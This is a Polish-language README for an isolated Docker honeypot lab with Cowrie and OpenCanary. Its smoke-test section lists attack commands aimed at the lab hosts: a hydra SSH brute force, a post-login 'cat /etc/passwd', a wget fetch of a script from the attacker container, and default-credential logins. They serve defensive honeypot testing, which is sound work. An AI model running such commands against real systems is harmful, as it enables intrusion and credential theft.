# Honeypot w odizolowanym laboratorium (Docker)

## Wymagania
- Docker Engine z pluginem Compose (`docker compose`); testowane na Docker 29.10.2 + Compose v5.8.1 (Debian 13)
- Sieć `labnet` używa trybu `gateway_mode_ipv4: isolated` (most bez adresu na hoście)

## Start
```bash
docker compose up -d --build
docker compose ps
```

Cowrie działa jako użytkownik `1000:1000`, żeby pliki w `logs/` należały do użytkownika hosta.
Jeśli masz inny UID/GID:
```bash
LAB_UID=$(id -u) LAB_GID=$(id -g) docker compose up -d --build
```

## Adresy w sieci labnet (10.66.0.0/24, internal)
| Host | IP | Udaje |
|---|---|---|
| hp-cowrie (srv-backup01) | 10.66.0.10 | Linux: SSH 22, Telnet 23 |
| hp-opencanary (WS-KSIEG-01) | 10.66.0.20 | Windows: FTP 21, HTTP 80 (IIS), MSSQL 1433, RDP 3389 |
| hp-attacker | 10.66.0.100 | kontrolowane zrodlo ruchu |

Sieć nie ma wyjścia do internetu, a host nie ma w niej adresu: kontenery nie dosięgną usług hosta,
a host nie dosięgnie honeypotów (logi czyta się z plików w `logs/`).

## Test dymny
```bash
docker compose exec attacker bash

# izolacja - ma NIE dzialac
curl -m 5 https://example.com || echo "OK: brak internetu"

# skan
nmap -sV 10.66.0.10 10.66.0.20

# brute force SSH (jedno poprawne konto: admin / Backup2024!)
hydra -L /wordlists/users.txt -P /wordlists/passwords.txt -t 4 ssh://10.66.0.10

# sesja "po wlamaniu"
sshpass -p 'Backup2024!' ssh -o StrictHostKeyChecking=no admin@10.66.0.10 \
  'uname -a; id; cat /etc/passwd; wget http://10.66.0.100/x.sh'

# upload pliku (Cowrie zapisze go w logs/cowrie/lib/downloads/<sha256>)
echo 'echo pwned' > /tmp/x.sh
sshpass -p 'Backup2024!' scp -o StrictHostKeyChecking=no /tmp/x.sh admin@10.66.0.10:/tmp/

# uslugi "Windows"
curl -s -d 'username=admin&password=admin' http://10.66.0.20/index.html -o /dev/null -w '%{http_code}\n'
lftp -u admin,admin -e 'ls; bye' 10.66.0.20
tsql -H 10.66.0.20 -p 1433 -U sa -P sa
nmap -p 3389 --script rdp-ntlm-info 10.66.0.20
```

## Logi (na hoscie)
- Cowrie: `logs/cowrie/log/cowrie.json` (JSON lines; zdarzenia `cowrie.login.failed`, `cowrie.login.success`, `cowrie.command.input`, ...)
- Cowrie, nagrania sesji: `logs/cowrie/lib/tty/`, odtwarzanie:
  `docker exec -w /cowrie/cowrie-git hp-cowrie /cowrie/cowrie-env/bin/python3 -m cowrie.scripts.playlog -m 0 var/lib/cowrie/tty/<plik>`
- Cowrie, przeslane pliki: `logs/cowrie/lib/downloads/` (nazwa = SHA-256)
- OpenCanary: `logs/opencanary/opencanary.log` (JSON lines; pole `logtype` = typ zdarzenia)

Na zywo: `tail -f logs/cowrie/log/cowrie.json | jq -c '{t:.timestamp,e:.eventid,src:.src_ip,u:.username,p:.password,cmd:.input}'`

## Reset danych
```bash
docker compose down
./clear-logs.sh
```
